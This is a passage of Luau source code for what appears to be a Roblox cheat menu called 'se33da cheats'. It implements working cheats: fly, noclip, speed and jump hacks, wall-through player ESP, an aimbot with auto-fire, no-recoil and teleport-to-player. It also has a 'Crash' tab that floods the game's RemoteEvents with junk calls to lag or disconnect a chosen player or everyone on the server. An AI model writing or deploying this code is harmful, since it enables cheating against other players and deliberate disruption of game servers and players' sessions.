        local p = math.clamp((os.clock() - t0) / duration, 0, 1)
        local eased = 1 - (1 - p) ^ 3
        if loadFill and loadFill.Parent then
            loadFill.Size = UDim2.new(eased, 0, 1, 0)
            loadPercent.Text = string.format("%d%%", math.floor(eased * 100))
            for _, line in ipairs(bootLines) do
                if p >= line[1] then
                    loadLog.Text = line[2]
                end
            end
        end
        if p >= 1 then
            finishLoading()
            break
        end
        task.wait(0.03)
    end
end)

-- features ------------------------------------------------------------------
local FLY_SPEED = 55
local flyBV, flyGyro

local function cleanupFly()
    if flyBV then
        flyBV:Destroy()
        flyBV = nil
    end
    if flyGyro then
        flyGyro:Destroy()
        flyGyro = nil
    end
end

local function ensureFly(hrp)
    if flyBV and flyBV.Parent == hrp then return end
    cleanupFly()
    flyBV = Instance.new("BodyVelocity")
    flyBV.Name = "se33da_fly"
    flyBV.MaxForce = Vector3.new(1e5, 1e5, 1e5)
    flyBV.P = 1250
    flyBV.Velocity = Vector3.zero
    flyBV.Parent = hrp
    flyGyro = Instance.new("BodyGyro")
    flyGyro.Name = "se33da_gyro"
    flyGyro.MaxTorque = Vector3.new(1e5, 1e5, 1e5)
    flyGyro.P = 3000
    flyGyro.D = 500
    flyGyro.CFrame = hrp.CFrame
    flyGyro.Parent = hrp
end

-- free camera ----------------------------------------------------------------
local freecamBound = false
local fcTouch = {}
local fcKeys = {
    [Enum.KeyCode.W] = "fwd",
    [Enum.KeyCode.S] = "back",
    [Enum.KeyCode.A] = "left",
    [Enum.KeyCode.D] = "right",
    [Enum.KeyCode.Space] = "up",
    [Enum.KeyCode.LeftControl] = "down",
    [Enum.KeyCode.LeftShift] = "fast",
}

local function freecamTick(dt)
    local fc = st.freecam
    local cam = workspace.CurrentCamera
    if not cam or not fc.pos then return end
    local speed = (fc.fast and 140 or 55) * dt
    local rot = CFrame.fromEulerAnglesYXZ(fc.pitch, fc.yaw, 0)
    local move = Vector3.zero
    if fc.fwd then move += rot.LookVector end
    if fc.back then move -= rot.LookVector end
    if fc.right then move += rot.RightVector end
    if fc.left then move -= rot.RightVector end
    if fc.up then move += Vector3.yAxis end
    if fc.down then move -= Vector3.yAxis end
    if move.Magnitude > 0 then
        fc.pos += move.Unit * speed
    end
    cam.CFrame = CFrame.new(fc.pos) * rot
end

local function setFreecam(on)
    local fc = st.freecam
    fc.on = on and true or false
    local cam = workspace.CurrentCamera
    if fc.on then
        if not freecamBound and cam then
            fc.pos = cam.CFrame.Position
            local rx, ry = cam.CFrame:ToOrientation()
            fc.pitch, fc.yaw = rx, ry
            cam.CameraType = Enum.CameraType.Scriptable
            RunService:BindToRenderStep("se33da_freecam", Enum.RenderPriority.Camera.Value + 20, freecamTick)
            freecamBound = true
        end
    elseif freecamBound then
        RunService:UnbindFromRenderStep("se33da_freecam")
        freecamBound = false
        if cam then
            cam.CameraType = Enum.CameraType.Custom
            local hum = getHumanoid()
            if hum then cam.CameraSubject = hum end
        end
        fc.fwd, fc.back, fc.left, fc.right = false, false, false, false
        fc.up, fc.down, fc.fast = false, false, false
    end
end

track(UserInputService.InputBegan:Connect(function(input, gameProcessed)
    local fc = st.freecam
    if not fc.on then return end
    if input.UserInputType == Enum.UserInputType.Touch and not gameProcessed then
        fcTouch[input] = input.Position
    end
    if gameProcessed then return end
    local key = fcKeys[input.KeyCode]
    if key then fc[key] = true end
end))

track(UserInputService.InputEnded:Connect(function(input)
    local fc = st.freecam
    fcTouch[input] = nil
    local key = fcKeys[input.KeyCode]
    if key then fc[key] = false end
end))

track(UserInputService.InputChanged:Connect(function(input)
    local fc = st.freecam
    if not fc.on then return end
    if input.UserInputType == Enum.UserInputType.MouseMovement then
        fc.yaw -= input.Delta.X * 0.0025
        fc.pitch = math.clamp(fc.pitch - input.Delta.Y * 0.0025, -1.5, 1.5)
    elseif input.UserInputType == Enum.UserInputType.Touch then
        local last = fcTouch[input]
        if last then
            local delta = input.Position - last
            fc.yaw -= delta.X * 0.004
            fc.pitch = math.clamp(fc.pitch - delta.Y * 0.004, -1.5, 1.5)
            fcTouch[input] = input.Position
        end
    end
end))

-- fullbright ----------------------------------------------------------------
local lightingSaved
local function setFullbright(on)
    st.fullbright = on and true or false
    if st.fullbright then
        if not lightingSaved then
            lightingSaved = {
                Ambient = Lighting.Ambient,
                OutdoorAmbient = Lighting.OutdoorAmbient,
                Brightness = Lighting.Brightness,
                ClockTime = Lighting.ClockTime,
                FogStart = Lighting.FogStart,
                FogEnd = Lighting.FogEnd,
                GlobalShadows = Lighting.GlobalShadows,
            }
        end
        Lighting.Ambient = Color3.fromRGB(180, 180, 180)
        Lighting.OutdoorAmbient = Color3.fromRGB(180, 180, 180)
        Lighting.Brightness = 2.5
        Lighting.ClockTime = 12
        Lighting.FogStart = 1e7
        Lighting.FogEnd = 1e7
        Lighting.GlobalShadows = false
    elseif lightingSaved then
        for key, value in pairs(lightingSaved) do
            Lighting[key] = value
        end
        lightingSaved = nil
    end
end

-- esp -----------------------------------------------------------------------
local espData = setmetatable({}, { __mode = "k" })
local ESP_FILL = Color3.fromRGB(255, 64, 120)

local function espRemove(plr)
    local entry = espData[plr]
    if not entry then return end
    if entry.highlight then entry.highlight:Destroy() end
    if entry.billboard then entry.billboard:Destroy() end
    espData[plr] = nil
end

local function espClearAll()
    for plr in pairs(espData) do
        espRemove(plr)
    end
end

local function updateESP()
    local cam = workspace.CurrentCamera
    if not cam then return end
    local myTeam = LocalPlayer.Team

    for _, plr in ipairs(Players:GetPlayers()) do
        if plr ~= LocalPlayer then
            local char = plr.Character
            local hrp = char and char:FindFirstChild("HumanoidRootPart")
            local head = char and (char:FindFirstChild("Head") or hrp)
            local ally = st.espTeam and myTeam ~= nil and plr.Team == myTeam
            if not (char and hrp and head) or ally then
                espRemove(plr)
            else
                local entry = espData[plr]
                if not entry or entry.char ~= char then
                    espRemove(plr)
                    local highlight = Instance.new("Highlight")
                    highlight.Name = "se33da_esp"
                    highlight.Adornee = char
                    highlight.DepthMode = Enum.HighlightDepthMode.AlwaysOnTop
                    highlight.FillColor = ESP_FILL
                    highlight.FillTransparency = 0.55
                    highlight.OutlineColor = Color3.new(1, 1, 1)
                    highlight.OutlineTransparency = 0
                    highlight.Parent = char

                    local billboard = Instance.new("BillboardGui")
                    billboard.Name = "se33da_tag"
                    billboard.Adornee = head
                    billboard.Size = UDim2.fromOffset(210, 22)
                    billboard.StudsOffset = Vector3.new(0, 1.4, 0)
                    billboard.AlwaysOnTop = true
                    billboard.LightInfluence = 0
                    billboard.Parent = head
                    local label = Instance.new("TextLabel")
                    label.Size = UDim2.fromScale(1, 1)
                    label.BackgroundColor3 = Color3.fromRGB(12, 14, 28)
                    label.BackgroundTransparency = 0.3
                    label.TextColor3 = Color3.new(1, 1, 1)
                    label.Font = Enum.Font.GothamBold
                    label.TextSize = 13
                    label.Text = plr.DisplayName
                    label.Parent = billboard
                    local corner = Instance.new("UICorner")
                    corner.CornerRadius = UDim.new(0, 4)
                    corner.Parent = label

                    entry = { char = char, highlight = highlight, billboard = billboard, label = label }
                    espData[plr] = entry
                end
                if entry.label then
                    local dist = math.floor((hrp.Position - cam.CFrame.Position).Magnitude)
                    entry.label.Text = string.format("%s  %dm", plr.DisplayName, dist)
                end
            end
        end
    end

    local gone = {}
    for plr in pairs(espData) do
        if not plr.Parent then
            table.insert(gone, plr)
        end
    end
    for _, plr in ipairs(gone) do
        espRemove(plr)
    end
end

-- teleport ------------------------------------------------------------------
local function teleportTo(plr)
    local hrp = getHRP()
    local tChar = plr.Character
    local tHRP = tChar and tChar:FindFirstChild("HumanoidRootPart")
    if hrp and tHRP then
        hrp.CFrame = tHRP.CFrame * CFrame.new(0, 2.5, 2.5)
    end
end

-- noclip --------------------------------------------------------------------
local function setNoclip(on)
    st.noclip = on and true or false
    if not st.noclip then
        for part in pairs(st.noclipParts) do
            if part.Parent then
                part.CanCollide = true
            end
        end
        st.noclipParts = setmetatable({}, { __mode = "k" })
    end
end

-- invisible (client-side) ---------------------------------------------------
local function setInvisible(on)
    st.invisible = on and true or false
    if not st.invisible then
        for part, modifier in pairs(st.invisibleParts) do
            if part.Parent then
                part.LocalTransparencyModifier = modifier
            end
        end
        st.invisibleParts = setmetatable({}, { __mode = "k" })
        for gui in pairs(st.invisibleGui) do
            if gui.Parent then
                gui.Enabled = true
            end
        end
        st.invisibleGui = setmetatable({}, { __mode = "k" })
    end
end

-- aimbot: auto-track nearest player + auto shot -----------------------------
local aimBound = false

local function findAimTarget()
    local cam = workspace.CurrentCamera
    if not cam then return nil end
    local vp = cam.ViewportSize
    local center = Vector2.new(vp.X / 2, vp.Y / 2)
    local myTeam = LocalPlayer.Team
    local best, bestHead, bestDist = nil, nil, math.huge

    for _, plr in ipairs(Players:GetPlayers()) do
        if plr ~= LocalPlayer and isAlive(plr) then
            local ally = st.aim.team and myTeam ~= nil and plr.Team == myTeam
            if not ally then
                local head = getHead(plr)
                if head then
                    local sp = cam:WorldToViewportPoint(head.Position)
                    if sp.Z > 0 then
                        local flat = Vector2.new(sp.X, sp.Y)
                        local dist = (flat - center).Magnitude
                        if dist <= st.aim.fov and dist < bestDist then
                            best, bestHead, bestDist = plr, head, dist
                        end
                    end
                end
            end
        end
    end
    return best, bestHead
end

local function tryShoot()
    local cam = workspace.CurrentCamera
    local vp = cam and cam.ViewportSize or Vector2.new(1280, 720)
    pcall(function()
        VirtualUser:CaptureController()
        VirtualUser:ClickButton1(Vector2.new(vp.X / 2, vp.Y / 2))
    end)
    local click = mouse1click
    if type(click) == "function" then
        pcall(click)
    end
    local char = getChar()
    local tool = char and char:FindFirstChildOfClass("Tool")
    if tool then
        pcall(function() tool:Activate() end)
    end
end

local function aimTick()
    if not st.aim.on or st.freecam.on then return end
    local cam = workspace.CurrentCamera
    if not cam then return end
    local target, head = findAimTarget()
    if target and head then
        local goal = lookAtSafe(cam.CFrame.Position, head.Position)
        local alpha = math.clamp(st.aim.smooth / 100, 0.05, 1)
        cam.CFrame = cam.CFrame:Lerp(goal, alpha)
        if st.aim.autofire and os.clock() >= st.aim.nextShot then
            st.aim.nextShot = os.clock() + 0.12
            tryShoot()
        end
    end
end

local function setAim(on)
    st.aim.on = on and true or false
    if st.aim.on and not aimBound then
        RunService:BindToRenderStep("se33da_aim", Enum.RenderPriority.Camera.Value + 10, aimTick)
        aimBound = true
    elseif not st.aim.on and aimBound then
        RunService:UnbindFromRenderStep("se33da_aim")
        aimBound = false
        st.aim.nextShot = 0
    end
end

-- no recoil -----------------------------------------------------------------
local recoilBound = false
local lastCamCF = nil
local lastLookAt = 0

local function recoilTick()
    local cam = workspace.CurrentCamera
    if not cam or st.freecam.on then return end
    local hum = getHumanoid()
    if hum then
        hum.CameraOffset = Vector3.zero
    end
    if lastCamCF and (os.clock() - lastLookAt) > 0.15 then
        local pos = cam.CFrame.Position
        cam.CFrame = lookAtSafe(pos, pos + lastCamCF.LookVector)
    elseif math.abs(cam.CFrame.UpVector.X) + math.abs(cam.CFrame.UpVector.Z) > 0.01 then
        cam.CFrame = lookAtSafe(cam.CFrame.Position, cam.CFrame.Position + cam.CFrame.LookVector)
    end
    lastCamCF = cam.CFrame
end

local function setRecoil(on)
    st.norecoil = on and true or false
    if st.norecoil and not recoilBound then
        lastCamCF = workspace.CurrentCamera and workspace.CurrentCamera.CFrame or nil
        lastLookAt = 0
        RunService:BindToRenderStep("se33da_recoil", Enum.RenderPriority.Camera.Value + 11, recoilTick)
        recoilBound = true
    elseif not st.norecoil and recoilBound then
        RunService:UnbindFromRenderStep("se33da_recoil")
        recoilBound = false
        lastCamCF = nil
        local hum = getHumanoid()
        if hum then
            hum.CameraOffset = Vector3.zero
        end
    end
end

track(UserInputService.InputChanged:Connect(function(input)
    if input.UserInputType == Enum.UserInputType.MouseMovement then
        if input.Delta.Magnitude > 0 then
            lastLookAt = os.clock()
        end
    elseif input.UserInputType == Enum.UserInputType.Touch then
        lastLookAt = os.clock()
    end
end))

-- crash console: remote flood ------------------------------------------------
local crashStop = false
local unpackArgs = table.unpack or unpack

local function collectRemotes()
    local list = {}
    local rs = game:GetService("ReplicatedStorage")
    for _, obj in ipairs(rs:GetDescendants()) do
        if obj:IsA("RemoteEvent") then
            table.insert(list, obj)
            if #list >= 40 then
                break
            end
        end
    end
    return list
end

local function craftArgs(target)
    local args = {}
    if target then
        table.insert(args, target)
    end
    table.insert(args, math.random(1, 1000000))
    table.insert(args, Vector3.new(
        math.random(-10000, 10000),
        math.random(-10000, 10000),
        math.random(-10000, 10000)
    ))
    table.insert(args, "se33da")
    table.insert(args, { payload = string.rep("x", math.random(64, 512)) })
    return args
end

local function stopCrash()
    crashStop = true
end

local function runCrash(target, onStatus)
    if st.crash.busy then
        return false
    end
    st.crash.busy = true
    crashStop = false
    local remotes = collectRemotes()
    local label = target and target.DisplayName or "everyone"

    task.spawn(function()
        local tEnd = os.clock() + st.crash.duration
        local fired = 0
        local rate = math.max(1, st.crash.rate)
        if onStatus then
            onStatus(string.format("flooding %d remotes -> %s", #remotes, label))
        end
        while os.clock() < tEnd and not crashStop do
            for _, remote in ipairs(remotes) do
                if remote.Parent then
                    pcall(function()
                        remote:FireServer(unpackArgs(craftArgs(target)))
                    end)
                    fired += 1
                end
            end
            if onStatus then
                onStatus(string.format("%d calls · %.1fs left", fired, math.max(0, tEnd - os.clock())))
            end
            task.wait(1 / rate)
        end
        st.crash.busy = false
        if onStatus then
            onStatus(string.format("finished · %d calls", fired))
        end
    end)
    return true
end

-- pages ---------------------------------------------------------------------
local mainPage = createTab("Main", 1)

sectionLabel(mainPage, "movement")
createSlider(mainPage, "WalkSpeed", 16, 300, 16, function(v)
    st.speed.value = v
end)
createToggle(mainPage, "Speed Hack", false, function(on)
    st.speed.on = on
    local hum = getHumanoid()
    if on and hum then
        st.speed.orig = hum.WalkSpeed
    elseif hum then
        hum.WalkSpeed = st.speed.orig
    end
end)

createSlider(mainPage, "JumpPower", 50, 500, 50, function(v)
    st.jump.value = v
end)
createToggle(mainPage, "Jump Power", false, function(on)
    st.jump.on = on
    local hum = getHumanoid()
    if on and hum then
        st.jump.origUse = hum.UseJumpPower
        st.jump.origPower = hum.JumpPower
    elseif hum then
        hum.UseJumpPower = st.jump.origUse
        hum.JumpPower = st.jump.origPower
    end
end)

createToggle(mainPage, "Infinite Jump", false, function(on)
    st.infJump = on
end)
createToggle(mainPage, "Noclip", false, function(on)
    setNoclip(on)
end)

sectionLabel(mainPage, "flight")
createToggle(mainPage, "Fly", false, function(on)
    st.fly = on
    if not on then
        st.vertical = 0
        cleanupFly()
    end
end)

local flyRow = make("Frame", {
    Size = UDim2.new(1, 0, 0, 36),
    BackgroundTransparency = 1,
}, mainPage)
make("UIListLayout", {
    FillDirection = Enum.FillDirection.Horizontal,
    Padding = UDim.new(0, 6),
    SortOrder = Enum.SortOrder.LayoutOrder,
}, flyRow)

local function flyButton(label, order, up)
    local btn = make("TextButton", {
        Size = UDim2.new(0.5, -3, 1, 0),
        LayoutOrder = order,
        BackgroundColor3 = PAL.panel,
        Text = label,
        Font = Enum.Font.GothamBold,
        TextSize = 12,
        TextColor3 = PAL.accent,
        AutoButtonColor = false,
        BorderSizePixel = 0,
    }, flyRow)
    addCorner(btn, UDim.new(0, 8))
    addStroke(btn, PAL.stroke, 1, 0.55)
    bindHold(btn, function()
        st.vertical = up and 1 or -1
    end, function()
        st.vertical = 0
    end)
    return btn
end
flyButton("Ascend (hold)", 1, true)
flyButton("Descend (hold)", 2, false)

-- freecam pad ----------------------------------------------------------------
local freecamPad = make("Frame", {
    Name = "freecamPad",
    AnchorPoint = Vector2.new(1, 1),
    Position = UDim2.new(1, -14, 1, -120),
    Size = UDim2.fromOffset(188, 92),
    BackgroundTransparency = 1,
    Visible = false,
    ZIndex = 25,
}, screen)

local function padButton(label, position)
    local btn = make("TextButton", {
        Position = position,
        Size = UDim2.fromOffset(44, 44),
        BackgroundColor3 = PAL.panel2,
        BackgroundTransparency = 0.15,
        Text = label,
        Font = Enum.Font.GothamBold,
        TextSize = 16,
        TextColor3 = PAL.accent,
        AutoButtonColor = false,
        BorderSizePixel = 0,
        ZIndex = 25,
    }, freecamPad)
    addCorner(btn, UDim.new(0, 11))
    addStroke(btn, PAL.accent, 1, 0.6)
    return btn
end

local fcW = padButton("W", UDim2.fromOffset(0, 48))
local fcA = padButton("A", UDim2.fromOffset(48, 48))
local fcS = padButton("S", UDim2.fromOffset(96, 48))
local fcD = padButton("D", UDim2.fromOffset(144, 48))
local fcUp = padButton("^", UDim2.fromOffset(48, 0))
local fcDown = padButton("v", UDim2.fromOffset(96, 0))

bindHold(fcW, function() st.freecam.fwd = true end, function() st.freecam.fwd = false end)
bindHold(fcA, function() st.freecam.left = true end, function() st.freecam.left = false end)
bindHold(fcS, function() st.freecam.back = true end, function() st.freecam.back = false end)
bindHold(fcD, function() st.freecam.right = true end, function() st.freecam.right = false end)
bindHold(fcUp, function() st.freecam.up = true end, function() st.freecam.up = false end)
bindHold(fcDown, function() st.freecam.down = true end, function() st.freecam.down = false end)

createToggle(mainPage, "Free Camera", false, function(on)
    setFreecam(on)
    freecamPad.Visible = on
end)
make("TextLabel", {
    Size = UDim2.new(1, 0, 0, 38),
    BackgroundTransparency = 1,
    Font = Enum.Font.GothamMedium,
    Text = "Freecam: PC uses WASD + Space/Ctrl (Shift boost), mouse to look. Phone: pad + drag anywhere to look.",
    TextSize = 10,
    TextColor3 = PAL.sub,
    TextWrapped = true,
    TextXAlignment = Enum.TextXAlignment.Left,
    TextYAlignment = Enum.TextYAlignment.Top,
}, mainPage)

-- aim page ------------------------------------------------------------------
local aimPage = createTab("Aim", 2)

sectionLabel(aimPage, "targeting")
createToggle(aimPage, "Aimbot (auto-track nearest)", false, function(on)
    setAim(on)
end)
createToggle(aimPage, "Auto Shot", false, function(on)
    st.aim.autofire = on
end)
createToggle(aimPage, "Team Check", false, function(on)
    st.aim.team = on
end)
createToggle(aimPage, "No Recoil", false, function(on)
    setRecoil(on)
end)

sectionLabel(aimPage, "tuning")
createSlider(aimPage, "Aimbot FOV", 40, 600, 240, function(v)
    st.aim.fov = v
end)
createSlider(aimPage, "Aim Smoothness", 5, 100, 65, function(v)
    st.aim.smooth = v
end)
make("TextLabel", {
    Size = UDim2.new(1, 0, 0, 52),
    BackgroundTransparency = 1,
    Font = Enum.Font.GothamMedium,
    Text = "Auto Shot taps the screen center, clicks the mouse and activates your equipped tool - whichever the game listens to.",
    TextSize = 10,
    TextColor3 = PAL.sub,
    TextWrapped = true,
    TextXAlignment = Enum.TextXAlignment.Left,
    TextYAlignment = Enum.TextYAlignment.Top,
}, aimPage)

-- visual page ---------------------------------------------------------------
local visualPage = createTab("Visual", 3)

sectionLabel(visualPage, "players")
createToggle(visualPage, "Player ESP", false, function(on)
    st.esp = on
    if on then
        updateESP()
    else
        espClearAll()
    end
end)
createToggle(visualPage, "ESP Team Check", false, function(on)
    st.espTeam = on
    if st.esp then updateESP() end
end)

sectionLabel(visualPage, "world")
createToggle(visualPage, "Fullbright", false, function(on)
    setFullbright(on)
end)
createToggle(visualPage, "Invisible (local)", false, function(on)
    setInvisible(on)
end)
make("TextLabel", {
    Size = UDim2.new(1, 0, 0, 38),
    BackgroundTransparency = 1,
    Font = Enum.Font.GothamMedium,
    Text = "Invisible hides your avatar on your screen only - other clients keep rendering it.",
    TextSize = 10,
    TextColor3 = PAL.sub,
    TextWrapped = true,
    TextXAlignment = Enum.TextXAlignment.Left,
    TextYAlignment = Enum.TextYAlignment.Top,
}, visualPage)

-- players page --------------------------------------------------------------
local playersPage = createTab("Players", 4)

local playersRefresh = createButton(playersPage, "Refresh player list", PAL.panel2, function() end)
local playersList = make("Frame", {
    Size = UDim2.new(1, 0, 0, 0),
    BackgroundTransparency = 1,
    AutomaticSize = Enum.AutomaticSize.Y,
}, playersPage)
make("UIListLayout", {
    Padding = UDim.new(0, 5),
    SortOrder = Enum.SortOrder.LayoutOrder,
}, playersList)

local playerRows = {}

local function refreshPlayers()
    for _, row in ipairs(playerRows) do
        if row then row:Destroy() end
    end
    table.clear(playerRows)

    local count = 0
    for _, plr in ipairs(Players:GetPlayers()) do
        if plr ~= LocalPlayer then
            count += 1
            local row = make("TextButton", {
                Size = UDim2.new(1, 0, 0, 36),
                BackgroundColor3 = PAL.panel,
                Text = "",
                AutoButtonColor = false,
                BorderSizePixel = 0,
                LayoutOrder = count,
            }, playersList)
            addCorner(row, UDim.new(0, 8))
            addStroke(row, PAL.stroke, 1, 0.55)
            make("TextLabel", {
                Position = UDim2.new(0, 12, 0, 0),
                Size = UDim2.new(1, -70, 1, 0),
                BackgroundTransparency = 1,
                Font = Enum.Font.GothamMedium,
                Text = plr.DisplayName .. "  @" .. plr.Name,
                TextSize = 12,
                TextColor3 = PAL.text,
                TextXAlignment = Enum.TextXAlignment.Left,
                TextTruncate = Enum.TextTruncate.AtEnd,
            }, row)
            make("TextLabel", {
                Position = UDim2.new(1, -58, 0, 0),
                Size = UDim2.new(0, 46, 1, 0),
                BackgroundTransparency = 1,
                Font = Enum.Font.GothamBold,
                Text = "TP",
                TextSize = 12,
                TextColor3 = PAL.accent,
                TextXAlignment = Enum.TextXAlignment.Right,
            }, row)
            row.Activated:Connect(function()
                teleportTo(plr)
                notify("teleported to " .. plr.DisplayName)
            end)
            table.insert(playerRows, row)
        end
    end
    if count == 0 then
        local empty = make("TextLabel", {
            Size = UDim2.new(1, 0, 0, 30),
            BackgroundTransparency = 1,
            Font = Enum.Font.GothamMedium,
            Text = "no other players in this server",
            TextSize = 11,
            TextColor3 = PAL.sub,
            TextXAlignment = Enum.TextXAlignment.Left,
        }, playersList)
        table.insert(playerRows, empty)
    end
end
playersRefresh.Activated:Connect(refreshPlayers)
tabHooks[4] = refreshPlayers

-- crash page ----------------------------------------------------------------
local crashPage = createTab("Crash", 5)

sectionLabel(crashPage, "target")
local crashSelected = nil
local crashSelectedLabel = make("TextLabel", {
    Size = UDim2.new(1, 0, 0, 18),
    BackgroundTransparency = 1,
    Font = Enum.Font.GothamBold,
    Text = "target: everyone",
    TextSize = 11,
    TextColor3 = PAL.accent,
    TextXAlignment = Enum.TextXAlignment.Left,
}, crashPage)

local crashList = make("Frame", {
    Size = UDim2.new(1, 0, 0, 0),
    BackgroundTransparency = 1,
    AutomaticSize = Enum.AutomaticSize.Y,
}, crashPage)
make("UIListLayout", {
    Padding = UDim.new(0, 4),
    SortOrder = Enum.SortOrder.LayoutOrder,
}, crashList)

local crashRows = {}

local function paintCrashRows()
    for _, entry in ipairs(crashRows) do
        local selected = entry.plr == crashSelected
        entry.row.BackgroundColor3 = selected and PAL.panel3 or PAL.panel
        entry.row.TextColor3 = selected and PAL.accent or PAL.text
    end
    crashSelectedLabel.Text = "target: " .. (crashSelected and crashSelected.DisplayName or "everyone")
end

local function refreshCrashTargets()
    if crashSelected and not crashSelected.Parent then
        crashSelected = nil
    end
    for _, entry in ipairs(crashRows) do
        entry.row:Destroy()
    end
    table.clear(crashRows)

    local order = 0
    local function addTarget(plr, label)
        order += 1
        local row = make("TextButton", {
            Size = UDim2.new(1, 0, 0, 32),
            BackgroundColor3 = PAL.panel,
            Text = label,
            Font = Enum.Font.GothamMedium,
            TextSize = 12,
            TextColor3 = PAL.text,
            TextXAlignment = Enum.TextXAlignment.Left,
            AutoButtonColor = false,
            BorderSizePixel = 0,
            LayoutOrder = order,
        }, crashList)
        addCorner(row, UDim.new(0, 7))
        addStroke(row, PAL.stroke, 1, 0.55)
        make("UIPadding", { PaddingLeft = UDim.new(0, 12) }, row)
        row.Activated:Connect(function()
            crashSelected = plr
            paintCrashRows()
        end)
        table.insert(crashRows, { row = row, plr = plr })
    end
    addTarget(nil, "Everyone")
    for _, plr in ipairs(Players:GetPlayers()) do
        if plr ~= LocalPlayer then
            addTarget(plr, plr.DisplayName .. "  @" .. plr.Name)
        end
    end
    paintCrashRows()
end

sectionLabel(crashPage, "settings")
createSlider(crashPage, "Calls / second", 1, 20, 5, function(v)
    st.crash.rate = v
end)
createSlider(crashPage, "Duration (s)", 1, 15, 4, function(v)
    st.crash.duration = v
end)

local crashStatus = make("TextLabel", {
    Size = UDim2.new(1, 0, 0, 18),
    BackgroundTransparency = 1,
    Font = Enum.Font.GothamMedium,
    Text = "idle",
    TextSize = 10,
    TextColor3 = PAL.sub,
    TextXAlignment = Enum.TextXAlignment.Left,
}, crashPage)

local function crashStatusSet(text)
    if crashStatus and crashStatus.Parent then
        crashStatus.Text = text
    end
end

createButton(crashPage, "Crash Selected Target", PAL.panel2, function()
    local ok = runCrash(crashSelected, crashStatusSet)
    if not ok then
        crashStatusSet("already running")
    end
end)
createButton(crashPage, "Crash Everyone", Color3.fromRGB(52, 22, 38), function()
    local ok = runCrash(nil, crashStatusSet)
    if not ok then
        crashStatusSet("already running")
    end
end)
createButton(crashPage, "Stop", PAL.panel, function()
    stopCrash()
    crashStatusSet("stopped")
end)

make("TextLabel", {
    Size = UDim2.new(1, 0, 0, 52),
    BackgroundTransparency = 1,
    Font = Enum.Font.GothamMedium,
    Text = "Floods the game's RemoteEvents with junk calls. How hard it hits other clients depends on the game's replication; it can also lag or disconnect you.",
    TextSize = 10,
    TextColor3 = PAL.sub,
    TextWrapped = true,
    TextXAlignment = Enum.TextXAlignment.Left,
    TextYAlignment = Enum.TextYAlignment.Top,
}, crashPage)
tabHooks[5] = refreshCrashTargets

-- config page ---------------------------------------------------------------
local configPage = createTab("Config", 6)

sectionLabel(configPage, "utility")
createToggle(configPage, "Anti-AFK", false, function(on)
    st.antiafk = on
end)
createButton(configPage, "Reset Character", PAL.panel, function()
    local hum = getHumanoid()
    if hum then
        hum.Health = 0
    end
end)
createButton(configPage, "Rejoin Server", PAL.panel, function()
    TeleportService:Teleport(game.PlaceId, LocalPlayer)
end)
createButton(configPage, "Minimize UI", PAL.panel, function()
    setMinimized(true)
end)
createButton(configPage, "Unload se33da", PAL.panel2, function()
    if destroy then destroy() end
end)

sectionLabel(configPage, "about")
make("TextLabel", {
    Size = UDim2.new(1, 0, 0, 48),
    BackgroundTransparency = 1,
    RichText = true,
    Font = Enum.Font.GothamMedium,
    Text = '<font color="#00e5ff">se33da cheats</font> v3 · orbital · client-side Luau build · RightShift hides the UI on PC.',
    TextSize = 10,
    TextColor3 = PAL.sub,
    TextWrapped = true,
    TextXAlignment = Enum.TextXAlignment.Left,
    TextYAlignment = Enum.TextYAlignment.Top,
}, configPage)

track(Players.PlayerAdded:Connect(function()
    refreshPlayers()
    refreshCrashTargets()
end))
track(Players.PlayerRemoving:Connect(function()
    refreshPlayers()
    refreshCrashTargets()
end))

-- main loop -----------------------------------------------------------------
local gearTimer, espTimer, footerTimer = 0, 0, 0
local fps = 60

track(RunService.Heartbeat:Connect(function(dt)
    if dt > 0 then
        fps = fps * 0.94 + (1 / dt) * 0.06
    end

    local char = getChar()
    local hum = char and char:FindFirstChildOfClass("Humanoid")
    local hrp = char and char:FindFirstChild("HumanoidRootPart")

    if st.speed.on and hum then
        hum.WalkSpeed = st.speed.value
    end
    if st.jump.on and hum then
        hum.UseJumpPower = true
        hum.JumpPower = st.jump.value
    end

    gearTimer += dt
    if gearTimer >= 0.25 then
        gearTimer = 0
        if st.noclip and char then
            for _, part in ipairs(char:GetDescendants()) do
                if part:IsA("BasePart") and part.CanCollide then
                    st.noclipParts[part] = true
                    part.CanCollide = false
                end
            end
        end
        if st.invisible and char then
            for _, part in ipairs(char:GetDescendants()) do
                if part:IsA("BasePart") then
                    if st.invisibleParts[part] == nil then
                        st.invisibleParts[part] = part.LocalTransparencyModifier
                    end
                    if part.LocalTransparencyModifier ~= 1 then
                        part.LocalTransparencyModifier = 1
                    end
                elseif part:IsA("BillboardGui") then
                    if part.Enabled then
                        st.invisibleGui[part] = true
                        part.Enabled = false
                    end
                end
            end
        end
    end

    if st.fly and hrp and hum then
        ensureFly(hrp)
        local move = hum.MoveDirection
        local horizontal = Vector3.new(move.X, 0, move.Z) * FLY_SPEED
        flyBV.Velocity = Vector3.new(horizontal.X, st.vertical * FLY_SPEED, horizontal.Z)
        local cam = workspace.CurrentCamera
        local look = move.Magnitude > 0.05 and move or (cam and cam.CFrame.LookVector or Vector3.new(0, 0, -1))
        local flat = Vector3.new(look.X, 0, look.Z)
        if flat.Magnitude > 0.01 then
            flyGyro.CFrame = CFrame.lookAt(hrp.Position, hrp.Position + flat.Unit)
        end
    elseif flyBV then
        cleanupFly()
    end

    if st.esp then
        espTimer += dt
        if espTimer >= 0.5 then
            espTimer = 0
            updateESP()
        end
    end

    footerTimer += dt
    if footerTimer >= 0.5 then
        footerTimer = 0
        footerLabel.Text = string.format(
            "se33da v3 · orbital · %d players · %d fps",
            #Players:GetPlayers(),
            math.floor(fps + 0.5)
        )
    end
end))

track(UserInputService.JumpRequest:Connect(function()
    if st.infJump then
        local hum = getHumanoid()
        if hum then
            hum:ChangeState(Enum.HumanoidStateType.Jumping)
        end
    end
end))

track(LocalPlayer.Idled:Connect(function()
    if not st.antiafk then return end
    pcall(function()
        VirtualUser:CaptureController()
        VirtualUser:ClickButton2(Vector2.new())
    end)
end))

-- ambient animation ----------------------------------------------------------
pcall(function()
    TweenService:Create(
        rootStroke,
        TweenInfo.new(3.2, Enum.EasingStyle.Sine, Enum.EasingDirection.InOut, -1, true),
        { Transparency = 0.82 }
    ):Play()
end)
pcall(function()
    TweenService:Create(
        fabRing,
        TweenInfo.new(6, Enum.EasingStyle.Linear, Enum.EasingDirection.InOut, -1),
        { Rotation = 360 }
    ):Play()
end)
pcall(function()
    TweenService:Create(
        rootGlow,
        TweenInfo.new(4, Enum.EasingStyle.Sine, Enum.EasingDirection.InOut, -1, true),
        { Transparency = 0.98 }
    ):Play()
end)

